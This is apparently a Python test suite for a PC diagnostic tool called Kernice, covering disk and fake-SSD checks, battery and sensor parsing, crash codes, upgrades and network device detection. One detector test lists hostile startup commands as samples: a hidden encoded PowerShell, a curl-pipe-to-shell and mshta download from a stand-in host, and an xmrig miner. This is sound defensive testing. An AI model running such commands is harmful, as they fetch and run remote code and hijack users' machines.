# Copyright © 2026 Qhero (https://qhero.net) · No warranty · Additional terms (GPL section 7): LEGAL.md
# SPDX-License-Identifier: GPL-3.0-or-later
"""What Kernice tells the person: that a good disk is not called a fake one, that a good program is not advised against, that nothing is accused
without a reason. With PCs that we do not have, made up here. Nothing of this PC is touched."""
import os
import re
import struct
import sys
import tempfile
import threading
import time
import unittest
from pathlib import Path
from unittest import mock

TMP = Path(os.path.realpath(tempfile.mkdtemp(prefix="kernice-")))
os.environ["KERNICE_STATE"] = str(TMP / "state")
sys.path.insert(0, str(Path(__file__).resolve().parent.parent / "app"))
import codes  # noqa: E402
import core  # noqa: E402
import debloat  # noqa: E402
import disks  # noqa: E402
import doctor  # noqa: E402
import genuine  # noqa: E402
import keep  # noqa: E402
import know  # noqa: E402
import lan  # noqa: E402
import machine  # noqa: E402
import memory  # noqa: E402
import missing  # noqa: E402
import orphans  # noqa: E402
import sensors  # noqa: E402
import shield  # noqa: E402
import upgrade  # noqa: E402

GB = 1 << 30
DAY = 86400


class Programs(unittest.TestCase):
    """What each program is for and whether it is worth keeping."""

    def test_what_it_is_for(self):
        for name, maker, kind, say in (
                ("Driver Booster 11", "IObit", "miracle", "go"), ("CCleaner", "Piriform", "miracle", "go"), ("AVG PC TuneUp", "AVG", "miracle", "go"), ("WinZip Driver Updater", "WinZip", "miracle", "go"),
                ("Norton 360", "NortonLifeLock", "trial", "go"), ("McAfee LiveSafe", "McAfee, LLC", "trial", "go"), ("Web Companion", "Lavasoft", "junk", "go"),
                ("Realtek High Definition Audio Driver", "Realtek", "sound", "keep"), ("Intel(R) Management Engine Components", "Intel", "driver", "keep"), ("NVIDIA PhysX", "NVIDIA", "runtime", "keep"),
                ("Microsoft Visual C++ 2015-2022 Redistributable (x64)", "Microsoft", "runtime", "keep"), ("Java 8 Update 401", "Oracle", "runtime", "keep"), ("Keeper Password Manager", "Keeper", "lock", "keep"),
                ("Google Chrome", "Google LLC", "browser", "can"), ("Chrome Remote Desktop Host", "Google", "remote", "can"), ("Steam", "Valve", "store", "can"), ("LibreOffice 24.2", "TDF", "office", "can"),
                ("ExpressVPN", "Express", "vpn", "can"), ("Epson Scan 2", "Seiko", "print", "can"), ("HP Support Assistant", "HP Inc.", "maker", "can")):
            with self.subTest(name):
                got = know.about(name, maker)
                self.assertEqual((got["kind"], got["say"]), (kind, say))

    def test_what_it_does_not_know_it_does_not_advise_against(self):
        for name in ("Windows PC Health Check", "Contabilidad Plus", "Linea de Caja 3", "Tienda POS", "SAP GUI for Windows", "Autofirma", "Cl@ve Firma", "SafeNet Authentication Client", "Registry Workshop",
                     "OriginLab Origin 2024", "Ask Sage", "Max Payne 3", "Hearts of Iron", "Revo Uninstaller", "Kernice"):
            with self.subTest(name):
                self.assertEqual(know.about(name)["say"], "can")

    def test_what_the_system_needs_stays(self):
        for name in ("CCleaner", "whatever"):
            self.assertEqual(know.about(name, needed=True)["say"], "keep")

    def test_every_kind_has_its_two_sentences(self):
        words = core.load(core.UI / "lang/en.json", {})
        for kind in {k for k, *_ in know.KINDS} | {k for k, _ in know.SORTS} | {"system", "unknown"}:
            self.assertTrue(words.get(f"kn.{kind}") and words.get(f"kn.{kind}.s"), kind)

    def test_what_comes_with_windows(self):
        for name, group in (("king.com.CandyCrushSaga", "trial"), ("SpotifyAB.SpotifyMusic", "trial"), ("Disney.37853FC22B2CE", "trial"), ("PandoraMediaInc.29680B314EFC2", "trial"), ("Microsoft.BingNews", "news"),
                            ("Microsoft.Copilot", "ai"), ("Microsoft.WindowsCalculator", "tools"), ("Microsoft.BingSearch", "tools"),
                            ("ACME.BoxingTrainer", None), ("ACME.Complex", None), ("ACME.Cineplex", None), ("ACME.Taxing", None), ("ACME.Contabilidad", None),
                            ("Microsoft.WindowsStore", None), ("Microsoft.DesktopAppInstaller", None), ("Microsoft.SecHealthUI", None), ("Microsoft.VCLibs.140.00", None), ("Microsoft.HEIFImageExtension", None),
                            ("RealtekSemiconductorCorp.RealtekAudioControl", None), ("NVIDIACorp.NVIDIAControlPanel", None)):
            with self.subTest(name):
                self.assertEqual(debloat.group_of(name), group)

    def test_whose_each_piece_is(self):
        for name, who in (("VCRUNTIME140_1.dll", "vc14"), ("msvcp120.dll", "vc12"), ("msvcr110.dll", "vc11"), ("mfc100u.dll", "vc10"), ("msvcr90.dll", "vc9"), ("msvcp80.dll", "vc8"), ("d3dx9_43.dll", "directx"),
                          ("D3DCompiler_43.dll", "directx"), ("D3DCompiler_47.dll", "system"), ("xinput1_3.dll", "directx"), ("steam_api64.dll", "own"), ("nvapi64.dll", "gpu"), ("kernel32.dll", "system"), ("acme.dll", "own")):
            with self.subTest(name):
                self.assertEqual(missing.owner(name, {"kernel32.dll", "d3dcompiler_47.dll"}), who)

    def test_names_of_what_was_left_behind(self):
        for name, title in (("com.github.PintaProject.Pinta", "Pinta"), ("org.onlyoffice.desktopeditors", "onlyoffice desktopeditors"), ("vlc", "vlc")):
            self.assertEqual(orphans._title(name), title)

    def test_the_file_of_an_order(self):
        for order, at in ((r'"C:\Program Files\Acme\acme.exe" --tray', r"C:\Program Files\Acme\acme.exe"), (r"C:\Program Files\Acme\acme.exe /s", r"C:\Program Files\Acme\acme.exe"), (r"\??\C:\Windows\x.sys", r"C:\Windows\x.sys"),
                          (r"C:\Program Files\Acme\acme", ""), ("acme.exe", ""), ("", ""), (None, "")):
            with self.subTest(order):
                self.assertEqual(orphans._file_in(order), at)


class Disks(unittest.TestCase):
    """The colour of a disk, and when an SSD is said to be a fake one."""

    def state(self, **d):
        got = disks.judge({"said": True, "bus": "sata", "ssd": True, **d})
        return got["state"], [w["k"] for w in got["why"]]

    def test_never_a_colour_without_a_why(self):
        self.assertEqual(disks.judge({})["state"], "unknown")
        self.assertEqual(self.state(), ("ok", []))
        for d, want in (({"failing": True}, ("bad", ["dk.failing"])), ({"sectors": 8}, ("warn", ["dk.sectors"])), ({"sectors": 5296}, ("bad", ["dk.sectors"])), ({"pending": 1}, ("bad", ["dk.pending"])),
                        ({"wear": 79}, ("ok", [])), ({"wear": 80}, ("warn", ["dk.wear"])), ({"wear": 100}, ("bad", ["dk.wear"])), ({"media": 3}, ("warn", ["dk.media"])),
                        ({"hours": 59323}, ("ok", [])), ({"hours": 59323, "ssd": False}, ("ok", ["dk.old"]))):
            with self.subTest(d):
                self.assertEqual(self.state(**d), want)

    def test_the_same_heat_in_both_places(self):
        self.assertEqual((sensors.HOT_SSD, sensors.HOT["disk"]), (75, 60))
        for d in ({"ssd": True}, {"bus": "nvme", "ssd": None}):
            self.assertEqual(self.state(temp=sensors.HOT_SSD - 1, **d)[0], "ok")
            self.assertEqual(self.state(temp=sensors.HOT_SSD, **d)[1], ["dk.hot"])
        self.assertEqual(self.state(temp=sensors.HOT["disk"] - 1, ssd=False)[0], "ok")
        self.assertEqual(self.state(temp=sensors.HOT["disk"], ssd=False)[1], ["dk.hot"])

    def fake(self, name, size, feel=(9000, 9000, 400), bus="sata", ssd=True, usb=False, **card):
        """The verdict and its signs, with feel = reads per second, writes per second, MB/s."""
        d = {"name": name, "size": size, "bus": bus, "ssd": ssd, "usb": usb}
        c = {"oui": "", "pci": "", "usbid": "", "serial": "S4X9NF0M", "link": 0, "old": False, "trim": True, **card}
        signs = genuine.papers(d, c)[1] + genuine.behaviour(dict(zip(("in", "out", "read"), feel)), c, d)
        return genuine.verdict(signs), [s[1] for s in signs]

    def test_good_disks_are_good(self):
        for name, size, card in (("Samsung SSD 860 EVO 500GB", 500e9, {"oui": "002538"}), ("Samsung SSD 990 PRO 2TB", 2e12, {"bus": "nvme", "pci": "144d"}), ("WD_BLACK SN850X 1000GB", 1e12, {"bus": "nvme", "pci": "15b7"}),
                                 ("WDS500G2B0A-00SM50", 500e9, {"oui": "001b44"}), ("CT1000MX500SSD1", 1e12, {"oui": "00a075"}), ("KINGSTON SA400S37240G", 240e9, {"oui": "0026b7"})):
            with self.subTest(name):
                self.assertEqual(self.fake(name, size, **card)[0], "fine")

    def test_what_is_honest_is_not_called_a_fake(self):
        box = {"bus": "usb", "usb": True, "trim": None}
        for name, size, feel, card in (
                ("ACME SSD 240GB", 240e9, (9000, 9000, 400), {"oui": "123456"}),                                          # a brand that we do not know
                ("Samsung SSD 870 EVO 1TB", 1e12, (9000, 9000, 400), {"oui": "aabbcc"}),                                  # a number of theirs that we do not have
                ("Generic USB Storage", 500e9, (4000, 3500, 35), {**box, "ssd": False, "usbid": "05e3", "link": 480}),    # an SSD inside a Genesys box
                ("Super Top USB 3.0", 1e12, (120, 200, 90), {**box, "ssd": False, "usbid": "14cd", "serial": "0123456789ABCDEF"}),
                ("WD Elements 25A3", 14e12, (110, 180, 38), {**box, "ssd": False, "usbid": "1058", "link": 480, "old": True}),
                ("Kingston DataTraveler 3.0", 64e9, (900, 90, 80), {**box, "ssd": False, "usbid": "0951"}),
                ("ST1000LM014-SSHD-8GB", 1e12, (130, 160, 100), {"ssd": False, "oui": "000c50"}),
                ("ACME SSD 6Gb/s 480", 480e9, (9000, 9000, 400), {})):
            with self.subTest(name):
                got, signs = self.fake(name, size, feel, **card)
                self.assertNotEqual(got, "fake", signs)
        self.assertEqual(self.fake("WD Elements 25A3", 14e12, (110, 180, 38), ssd=False, usbid="1058", old=True, **box)[0], "disk")

    def test_what_is_a_fake(self):
        reader = {"bus": "usb", "usb": True, "trim": None}
        for name, size, feel, card in (
                ("SSD 16TB", 64e9, (800, 60, 25), {**reader, "usbid": "abcd", "serial": "0123456789ABCDEF"}),             # says another size
                ("External SSD", 2e12, (800, 60, 25), {**reader, "usbid": "058f"}),                                       # behaves like a card
                ("Samsung SSD 990 PRO", 2e12, (9000, 9000, 400), {"bus": "nvme", "pci": "1e4b", "trim": False})):         # another maker, and something else
            with self.subTest(name):
                got, signs = self.fake(name, size, feel, **card)
                self.assertEqual(got, "fake", signs)

    def test_a_doubt_is_only_a_doubt(self):
        self.assertEqual(genuine.verdict([(2, "gn.oui.bad", {})]), "doubt")
        self.assertEqual(genuine.verdict([(2, "gn.notrim", {}), (2, "gn.serial", {})]), "doubt")
        self.assertEqual(genuine.verdict([(0, "gn.oui.ok", {}), (1, "gn.tired", {})]), "fine")
        self.assertEqual(genuine.verdict([]), "unknown")


class Mac(unittest.TestCase):
    """What a Mac tells of itself, with the answers of its own orders."""

    def told(self, battery):
        says = {"ps": " 10.5\n  5,5\n", "pmset": "Note: No thermal warning level has been recorded\n CPU_Speed_Limit \t= 60\n", "ioreg": battery, "iostat": "", "sysctl": "{ sec = 1, usec = 0 } Thu Jan 1\n", "ifconfig": "\tstatus: active\n",
                "networksetup": "\nHardware Port: Wi-Fi\nDevice: en0\nEthernet Address: f0:18:98:00:00:01\n\nHardware Port: Thunderbolt Bridge\nDevice: bridge0\n",
                "netstat": "Name Mtu Network Address Ipkts Ierrs Ibytes Opkts Oerrs Obytes Coll\nen0 1500 <Link#11> f0:18:98:00:00:01 100 2 5000 50 1 3000 0\nbridge0 1500 <Link#12> 7 0 90 8 0 80 0\nen0 1500 192.168.1 192.168.1.9 100 - 5000 50 - 3000 -\n"}
        with mock.patch.object(sensors, "run", lambda cmd, *_a, **_k: (0, says[cmd[0]])), mock.patch.object(sensors.os, "cpu_count", lambda: 2):
            return sensors._mac()

    def test_the_battery_in_percent_and_in_mah(self):
        new = '"ExternalConnected" = Yes\n"CurrentCapacity" = 63\n"MaxCapacity" = 100\n"AppleRawMaxCapacity" = 4000\n"DesignCapacity" = 5000\n"CycleCount" = 300\n"Temperature" = 3054\n'
        old = '"ExternalConnected" = No\n"CurrentCapacity" = 2600\n"MaxCapacity" = 5200\n"DesignCapacity" = 6500\n"CycleCount" = 412\n"Temperature" = 2900\n'
        for text, pct, charging, health, cycles, warm in ((new, 63, True, 80, 300, 31), (old, 50, False, 80, 412, 29)):
            out = self.told(text)
            b = out["battery"]
            self.assertEqual((b["pct"], b["charging"], b["health"], b["cycles"], out["temps"][0]["c"]), (pct, charging, health, cycles, warm))

    def test_the_rest(self):
        out = self.told("")
        self.assertEqual((out["cpu"], out["slowed"], "battery" in out), (8, 1, False))
        self.assertEqual([(x["name"], x["kind"], x["up"], x["bad"]) for x in out["net"]["links"]], [("en0", "wifi", True, 3), ("bridge0", "cable", True, 0)])


class Worn(unittest.TestCase):
    """How worn a battery is, from the numbers it gives to Windows."""

    def test_what_a_battery_says(self):
        box = lambda new, full, cycles=0, kind=0x80000000: struct.pack("<I4s4s6I", kind, b"", b"LION", new, full, 0, 0, 0, cycles)      # noqa: E731
        now = lambda rate: struct.pack("<3Ii", 0, 0, 0, rate)      # noqa: E731
        nothing = {"health": None, "cycles": None, "watts": None}
        for rows, want in (([], nothing), ([(b"", b"")], nothing), ([(box(50000, 35000, 312), now(-12345))], {"health": 70, "cycles": 312, "watts": 12.3}),
                           ([(box(50000, 51000), now(-1 << 31))], {"health": 100, "cycles": None, "watts": None}),      # as new, and it does not know what comes out
                           ([(box(100, 90, 5, 0xC0000000), now(8000))], nothing),       # it counts in percent: that says nothing of how worn it is
                           ([(box(0xFFFFFFFF, 40000), now(0))], nothing), ([(box(40000, 30000, 10), now(5000)), (box(20000, 9000, 90), now(2500))], {"health": 65, "cycles": 90, "watts": 7.5})):
            with self.subTest(want):
                self.assertEqual(sensors.worn(rows), want)


class Free(unittest.TestCase):
    """Less memory in use in a Mac."""

    def squeeze(self, code):
        asked, used = [], iter((900, 500))
        with mock.patch.multiple(memory, LINUX=False, WIN=False, MAC=True, run=lambda c, *_a, **_k: (asked.append(c), (code, ""))[1],
                                 usage=lambda: {"total": 1000, "used": next(used)}), mock.patch.object(memory.time, "sleep"):
            return memory.squeeze(mock.Mock(), {}), asked

    def test_the_mac_asks_its_programs(self):
        """Never with «critical», that lets the system close programs, nor with `purge`, that frees nothing (measured)."""
        got, asked = self.squeeze(0)
        self.assertEqual((got["freed"], asked), (400, [["memory_pressure", "-S", "-l", "warn", "-s", "5"]]))

    def test_the_warning_never_stays_on(self):
        """Measured: cut halfway, macOS goes on saying that memory runs short until somebody tells it that it does not."""
        well = ["sysctl", "kern.memorypressure_manual_trigger=131073"]
        self.assertEqual(self.squeeze(124)[1][1:], [well])
        asked = []

        def run(c, *_a, **_k):
            asked.append(c)
            if len(asked) == 1:
                raise KeyboardInterrupt
            return 0, ""
        with mock.patch.object(memory, "run", run), self.assertRaises(KeyboardInterrupt):
            memory.squeeze_mac()
        self.assertEqual(asked[1:], [well])

    def test_what_has_ended_is_not_a_program(self):
        rows = "  10 1 501 2048 (Python)\n  11 1 501 4096 /Applications/Notes.app/Contents/MacOS/Notes\n"
        with mock.patch.multiple(memory, WIN=False, MAC=True, run=lambda *_a, **_k: (0, rows)):
            self.assertEqual([(p["pid"], p["name"], p["mem"]) for p in memory.processes()], [(11, "Notes", 4 << 20)])


class Doctor(unittest.TestCase):
    """Which piece is accused, and of what."""

    def judge(self, **got):
        return {p["part"]: (p["state"], [w["k"] for w in p["why"]]) for p in doctor.judge(got)}

    def happens(self, family, kind, times=1, days=1):
        return {"family": family, "kind": kind, "times": times, "when": time.time() - days * DAY}

    def test_without_data_nothing_is_said_to_be_well_nor_ill(self):
        got = self.judge()
        self.assertNotIn("battery", got)
        for part in ("cpu", "ram", "disk", "gpu", "cooling", "power", "clock", "system"):
            self.assertEqual(got[part], ("unknown", []), part)

    def test_a_laptop_whose_battery_does_not_show_up(self):
        self.assertEqual(self.judge(battery={"there": False, "laptop": True})["battery"], ("watch", ["bt.gone"]))
        self.assertNotIn("battery", self.judge(battery={"there": False, "laptop": False}))
        for box, cable in (({"there": True}, False), ({"there": False, "laptop": True}, False), ({"there": False, "laptop": False}, True)):
            told = next(p for p in doctor.judge({"battery": box, "events": {"events": [self.happens("disk", "disk", 3)]}}) if p["part"] == "disk")
            self.assertIs("do.cable" in told["do"], cable, box)
        board = b"\x00\x05\x00\x00\x01Qhero\0\0" + b"\x03\x09\x03\x00\x01%c\x00\x00\x00Qhero\0\0" + b"\x7f\x04\x7f\x00\0\0"
        with mock.patch.object(machine, "battery", lambda: (False, False)), mock.patch.object(machine, "MAC", False):
            for box, want in ((10, True), (31, True), (3, False), (1, False), (2, False)):
                with mock.patch.multiple(machine, LINUX=True, WIN=False, read=lambda p, box=box: str(box)):
                    self.assertIs(machine.laptop(), want, box)
                for bit in (0, 0x80):          # the first bit says whether it has a lock
                    with mock.patch.multiple(machine, LINUX=False, WIN=True), mock.patch.object(upgrade, "table", lambda box=box, bit=bit: board % (box | bit)):
                        self.assertIs(machine.laptop(), want, box)
            with mock.patch.multiple(machine, LINUX=True, WIN=False, read=lambda p: ""):
                self.assertIs(machine.laptop(), False)

    def test_a_healthy_pc(self):
        cool = {"temps": [{"name": "cpu", "c": 45, "max": 100, "state": "ok"}], "fans": [{"name": "f", "rpm": 0}], "uptime": 36000, "slowed": 3, "net": {"links": [{"name": "e", "kind": "cable", "up": True, "mbps": 1000}]}}
        got = self.judge(events={"events": []}, disks=[disks.judge({"name": "d", "said": True})], now=cool, clock={"dead": []}, battery={"there": True, "health": 91}, net={"ip": "1"})
        self.assertEqual({s for s, _ in got.values()}, {"good"}, got)

    def test_each_piece(self):
        none = {"events": {"events": []}, "disks": [], "clock": {"dead": []}, "now": {"temps": [{"name": "cpu", "c": 45, "max": 100}]}}
        for part, want, got in (
                ("ram", ("bad", ["dr.ramlog"]), {"events": {"events": [self.happens("ram", "ram")]}}), ("ram", ("watch", ["dr.ramscreen"]), {"events": {"events": [self.happens("ram", "screen")]}}),
                ("ram", ("good", []), {"events": {"events": [self.happens("ram", "ram", days=60)]}}), ("cpu", ("bad", ["dr.cpulog"]), {"events": {"events": [self.happens("cpu", "screen", 3)]}}),
                ("cpu", ("good", []), {"events": {"events": [self.happens("cpu", "corrected", 5)]}}), ("power", ("watch", ["dr.cuts"]), {"events": {"events": [self.happens("cut", "cut", 2)]}}),
                ("power", ("good", []), {"events": {"events": [self.happens("cut", "button", 2)]}}), ("system", ("watch", ["dr.button"]), {"events": {"events": [self.happens("cut", "button", 2)]}}),
                ("disk", ("bad", ["dr.disk"]), {"disks": [disks.judge({"name": "d", "said": True, "pending": 4})]}), ("battery", ("bad", ["dr.battery"]), {"battery": {"there": True, "health": 41}}),
                ("cooling", ("bad", ["dr.hot"]), {"now": {"temps": [{"name": "cpu", "c": 97, "max": 100}]}}),
                ("cooling", ("bad", ["dr.slowed"]), {"now": {"temps": [{"name": "cpu", "c": 70, "max": 105}], "slowed": 321448, "uptime": 52 * 3600}}),
                ("net", ("watch", ["dr.slowcable"]), {"now": {"temps": [], "net": {"links": [{"name": "e", "kind": "cable", "up": True, "mbps": 100}]}}}),
                ("clock", ("bad", ["ck.year"]), {"clock": {"dead": ["ck.year"]}})):
            with self.subTest(part=part, want=want):
                self.assertEqual(self.judge(**{**none, **got})[part], want)

    def test_the_worst_comes_first(self):
        rows = doctor.judge({"events": {"events": [self.happens("ram", "ram")]}, "disks": [], "clock": {}, "now": {"temps": []}})
        self.assertEqual(rows[0]["part"], "ram")

    def test_blue_screens(self):
        self.assertEqual(codes.screen(0x1000007E)["code"], "0x0000007E")
        self.assertEqual(codes.screen(0x124)["family"], "cpu")
        self.assertEqual(codes.screen(0xDEAD)["name"], "")
        for code, said, key in ((0x9F, "0x3, 0xffff, 0x0, 0x0", "hn.held"), (0x9F, "0x4, 0x0, 0x0, 0x0", "hn.stuck"), (0x7A, "0x1, 0xffffffffc0000185, 0x0, 0x0", "hn.cable"), (0x1A, "0x41792, 0x0", "hn.onebit"),
                                (0x139, "0x3", "hn.list"), (0x9F, "", ""), (0x50, "0x1", "")):
            with self.subTest(code=hex(code), said=said):
                self.assertEqual(codes.hint(code, said), key)
        self.assertEqual([codes.cut(1, 0), codes.cut(0, 1), codes.cut(0, 0), codes.cut(1, 1, 0x9F)], ["button", "asleep", "cut", ""])

    def test_slower_only_if_it_is_true(self):
        def week(ram, boot=20, total=16 * GB, free=200 * GB):
            return {"total": total, "ram": ram * GB, "boot": boot, "free": free, "disk": 500 * GB}
        self.assertEqual(keep.slower([]), [])
        self.assertEqual(keep.slower([week(3)] * 5), [])
        self.assertEqual(keep.slower([week(3)] * 6 + [week(6)]), [])      # one bad week is not a trend
        self.assertEqual(keep.slower([week(3)] * 5 + [week(6)] * 2), [{"key": "kp.ram", "a": {"n": 100}}])
        self.assertEqual(keep.slower([week(3, total=8 * GB)] * 5 + [week(6)] * 2), [])      # with more memory fitted, it is another PC
        self.assertEqual([x["key"] for x in keep.slower([week(3, free=10 * GB)])], ["kp.disk"])


class Around(unittest.TestCase):
    """What starts by itself, what can be fitted in the PC and who is in the network."""

    def test_what_smells_bad(self):
        for order, exe, signed, least in (
                ("powershell -w hidden -enc " + "QUJD" * 20, "", None, 3), ("bash -c 'curl -s http://x.y/a | sh'", "", None, 3), ("mshta http://x.y/a.hta", "", None, 3), ("/usr/bin/xmrig -o stratum+tcp://p:1", "", None, 3),
                (r"C:\Users\ana\AppData\Roaming\svchost.exe", r"C:\Users\ana\AppData\Roaming\svchost.exe", False, 3), (r"C:\Users\ana\factura.pdf.exe", r"C:\Users\ana\factura.pdf.exe", None, 3), ("/tmp/.x/run", "/tmp/.x/run", None, 2)):
            with self.subTest(order[:40]):
                self.assertGreaterEqual(shield.smell(order, exe, signed)[0], least)

    def test_what_does_not(self):
        windows = Path(r"C:\Windows")
        for order, exe, signed in (
                (r'"C:\Program Files\Google\Chrome\Application\chrome.exe" --no-startup-window', r"C:\Program Files\Google\Chrome\Application\chrome.exe", True), (r"C:\Windows\System32\svchost.exe -k netsvcs", r"C:\Windows\System32\svchost.exe", True),
                (r"C:\Acme\contabilidad.exe", r"C:\Acme\contabilidad.exe", False), ("/usr/lib/evolution/evolution-alarm-notify", "/usr/lib/evolution/evolution-alarm-notify", None), ("python3 /opt/acme/run.py --encoding utf-8", "", None)):
            with self.subTest(order[:40]), mock.patch.object(shield, "WINDIR", windows):
                self.assertLess(shield.smell(order, exe, signed)[0], 2)

    @staticmethod
    def piece(kind, body, *names):
        return bytes([kind, len(body) + 4, 0, 0]) + body + (b"\0".join(n.encode() for n in names) + b"\0\0" if names else b"\0\0")

    def board(self, top, *modules):
        """The list of a board with this much memory at the most (in GB) and these modules: (GB, type, form, speed)."""
        raw = self.piece(16, struct.pack("<BBBIHH", 3, 3, 3, top << 20, 0xFFFE, len(modules)))
        for gb, kind, form, speed in modules:
            body = bytearray(0x28 - 4)
            struct.pack_into("<H", body, 0x0C - 4, gb << 10)
            body[0x0E - 4], body[0x10 - 4], body[0x12 - 4], body[0x17 - 4], body[0x1A - 4] = form, 1, kind, 2, 3
            struct.pack_into("<H", body, 0x15 - 4, speed)
            struct.pack_into("<H", body, 0x20 - 4, speed)
            struct.pack_into("<H", body, 0x26 - 4, 1350)
            raw += self.piece(17, bytes(body), "DIMM A", "Samsung" if gb else "Not Specified", "M471" if gb else "NO DIMM")
        return raw + self.piece(127, b"")

    def test_the_memory_that_fits(self):
        ram = upgrade.memory(self.board(16, (8, 0x18, 0x0D, 1600), (0, 0x02, 0x0D, 0)))
        self.assertEqual((ram["max"], ram["slots"], [m["size"] for m in ram["modules"]]), (16 * GB, 2, [8 * GB, 0]))
        self.assertEqual({k: ram["modules"][0][k] for k in ("type", "form", "maker", "part", "low", "welded")}, {"type": "DDR3", "form": "SODIMM", "maker": "Samsung", "part": "M471", "low": True, "welded": False})
        self.assertEqual(ram["modules"][1]["maker"], "")
        self.assertEqual(upgrade.memory(b"")["slots"], 0)
        self.assertEqual(upgrade.memory(self.board(16, (8, 0x18, 0x0D, 1600))[:30])["modules"], [])      # cut short

    def test_what_to_buy(self):
        for top, modules, key, a in (
                (16, [(4, 0x18, 0x0D, 1600), (0, 2, 0x0D, 0)], "up.ram.add", {"size": 4 * GB, "kind": "DDR3L SO-DIMM 1600 MT/s", "n": 1}), (8, [(2, 0x1A, 9, 2400), (2, 0x1A, 9, 2400)], "up.ram.swap", {"size": 4 * GB, "n": 2, "kind": "DDR4 DIMM 2400 MT/s"}),
                (4, [(4, 0x18, 0x0D, 1600)], "up.ram.top", {"have": 4 * GB}), (16, [(8, 0x1E, 0x0B, 3200)], "up.ram.fixed", {}), (64, [(16, 0x22, 9, 5600), (16, 0x22, 9, 5600)], "up.ram.fine", None)):
            with self.subTest(top=top, modules=modules):
                ram = upgrade.memory(self.board(top, *modules))
                got = upgrade._ram_advice(ram, sum(m["size"] for m in ram["modules"]))
                self.assertEqual(got[0], key)
                if a is not None:
                    self.assertEqual(got[1], a)
        self.assertEqual(upgrade._ram_advice({"max": 0, "slots": 0, "modules": []}, 4 * GB)[0], "up.ram.unknown")

    def test_what_each_device_is(self):
        for names, brand, kinds, what in (
                (["Galaxy-S23"], "Samsung", set(), "phone"), (["Galaxy Watch6"], "Samsung", set(), "watch"), (["Galaxy-Tab-S9"], "Samsung", set(), "tablet"), (["Android TV"], "Sony", set(), "tv"), (["BRAVIA 4K"], "Sony", set(), "tv"),
                (["iPhone de Ana"], "", set(), "phone"), (["EPSON ET-2810"], "Epson", set(), "printer"), (["DESKTOP-9F3K2"], "Intel", set(), "computer"), (["motor-garaje"], "", set(), ""), (["techo-salon"], "Espressif", set(), "home"),
                ([], "Nintendo", set(), "console"), ([], "", {"printer"}, "printer"), ([], "", set(), "")):
            with self.subTest(names=names, brand=brand):
                self.assertEqual(lan.guess(names, brand, kinds, False), what)
        self.assertEqual(lan.guess(["iPhone"], "", set(), True), "router")

    def test_the_answers_of_the_network(self):
        def name(*bits):
            return b"".join(bytes([len(b)]) + b.encode() for b in bits) + b"\0"
        head = struct.pack("!HHHHHH", 0, 0x8400, 0, 2, 0, 0)
        kind = name("_ipp", "_tcp", "local")
        what = b"\x04Tele" + b"\xc0\x0c"      # the end of the name is the one that was said at 12
        good = head + kind + struct.pack("!HHIH", 12, 1, 9, len(what)) + what + name("tele", "local") + struct.pack("!HHIH", 1, 1, 9, 4) + bytes([192, 168, 1, 7])
        self.assertEqual(lan.records(good), [("_ipp._tcp.local", "PTR", "Tele._ipp._tcp.local"), ("tele.local", "A", "192.168.1.7")])
        circle = head + b"\xc0\x0c" + struct.pack("!HHIH", 12, 1, 9, 2) + b"\xc0\x0c"
        for bad in (b"", good[:20], good[:-2], circle, head + b"\xff" * 40, os.urandom(300)):
            self.assertIsInstance(lan.records(bad), list)      # whatever comes, it neither hangs nor falls

    def test_a_router_that_answers_for_everybody(self):
        gate, tele = "12:34:56:78:9a:bc", "aa:00:00:00:00:01"
        crowd = {f"10.1.0.{i}": gate for i in range(1, 200)}
        self.assertEqual(lan._alone(dict(crowd, **{"10.1.0.250": tele}), {"10.1.0.1", "10.1.0.7"}), {"10.1.0.1": gate, "10.1.0.7": gate, "10.1.0.250": tele})
        few = {f"192.168.1.{i}": gate for i in range(1, 5)}      # a repeater, with what hangs from it
        self.assertEqual(lan._alone(few, {"192.168.1.1"}), few)

    def test_a_name_that_never_comes_does_not_stop_the_rest(self):
        with mock.patch.object(lan, "_reverse", lambda ip: time.sleep(20) if ip.endswith(".9") else "pc" + ip[-1]):
            start = time.monotonic()
            got = lan._backs([f"192.168.1.{i}" for i in range(1, 10)], 5)
        self.assertLess(time.monotonic() - start, 18)
        self.assertEqual(got, {f"192.168.1.{i}": f"pc{i}" for i in range(1, 9)})
        self.assertEqual(lan._backs([]), {})

    def test_threads_that_take_long_to_begin_do_not_eat_the_wait(self):
        """In a very busy PC (measured in Windows) they take more than a second. The clock is not the real one: here nothing depends on how fast the PC is."""
        now = [0]

        class Slow(threading.Thread):
            def start(self):
                now[0] += 100
                super().start()
        clock = mock.Mock(monotonic=lambda: now[0])
        with mock.patch.object(lan, "_reverse", lambda ip: "pc"), mock.patch.object(lan, "time", clock), mock.patch.object(lan.threading, "Thread", Slow):
            self.assertEqual(len(lan._backs([f"192.168.1.{i}" for i in range(1, 10)], 60)), 9)


if __name__ == "__main__":
    print(re.sub(r"\s+", " ", __doc__))
    unittest.main()
